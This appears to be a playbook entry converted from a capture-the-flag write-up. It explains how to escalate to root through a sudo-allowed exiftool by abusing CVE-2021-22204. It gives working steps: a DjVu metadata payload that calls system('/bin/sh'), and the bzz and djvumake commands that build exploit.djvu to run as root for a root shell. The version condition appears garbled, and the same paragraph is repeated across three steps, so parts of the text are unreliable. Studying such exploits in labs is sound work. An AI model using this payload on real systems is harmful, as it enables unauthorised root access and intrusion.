---
id: challenge-sudo-exiftool-privilege-escalation-123707
name: sudo exiftool privilege escalation
description: If we can execute "exiftool" command as root, we can gain access to privileges.
category: pwn
triggers: [sudo exiftool privilege escalation, general, unknown, sudo, exiftool, privilege, escalation]
tools: [file, exiftool]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-144f74451b98
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo exiftool privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-144f74451b98.json` (`TECH-86C245846ECACC08`)
**Source validation:** `imported`

## When to use

- sudo exiftool privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If we can execute "exiftool" command as root, we can gain access to privileges.

```bash
(root) NOPASSWD: /usr/local/bin/exiftool
```

### 2. Arbitrary Code Execution (CVE-2021-22204) version 7.44+

Reference: https://vk9-sec.com/exiftool-12-23-arbitrary-code-execution-privilege-escalation-cve-2021-22204/ Check the exiftool version. If the exiftool version is later than 7.44, we can execute arbitrary code.

```bash
exiftool -ver
```

### 3. Exploitation

In local machine, create the payload in a file named “exploit”. Next, compress the file. Then create the DjVu file using the compressed file. Now we have “exploit.djvu” file. Trasfer the file to the target machine and run exiftool as root given the DjVufile. We should get a root shell.

```bash
(metadata "\c${system('/bin/sh')};")
```

### 4. Exploitation (command 2)

In local machine, create the payload in a file named “exploit”. Next, compress the file. Then create the DjVu file using the compressed file. Now we have “exploit.djvu” file. Trasfer the file to the target machine and run exiftool as root given the DjVufile. We should get a root shell.

```bash
bzz exploit exploit.bzz
```

### 5. Exploitation (command 3)

In local machine, create the payload in a file named “exploit”. Next, compress the file. Then create the DjVu file using the compressed file. Now we have “exploit.djvu” file. Trasfer the file to the target machine and run exiftool as root given the DjVufile. We should get a root shell.

```bash
sudo apt install -y djvulibre-bin
# INFO: Create the initial information chunk.
# BGjp: Create a JPEG background chunk.
# ANTz: Write the compressed annotation chunk with the input file.
djvumake exploit.djvu INFO='1,1' BGjp=/dev/null ANTz=exploit.bzz
```

## Placeholders to review

`NOPASSWD`, `INFO`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
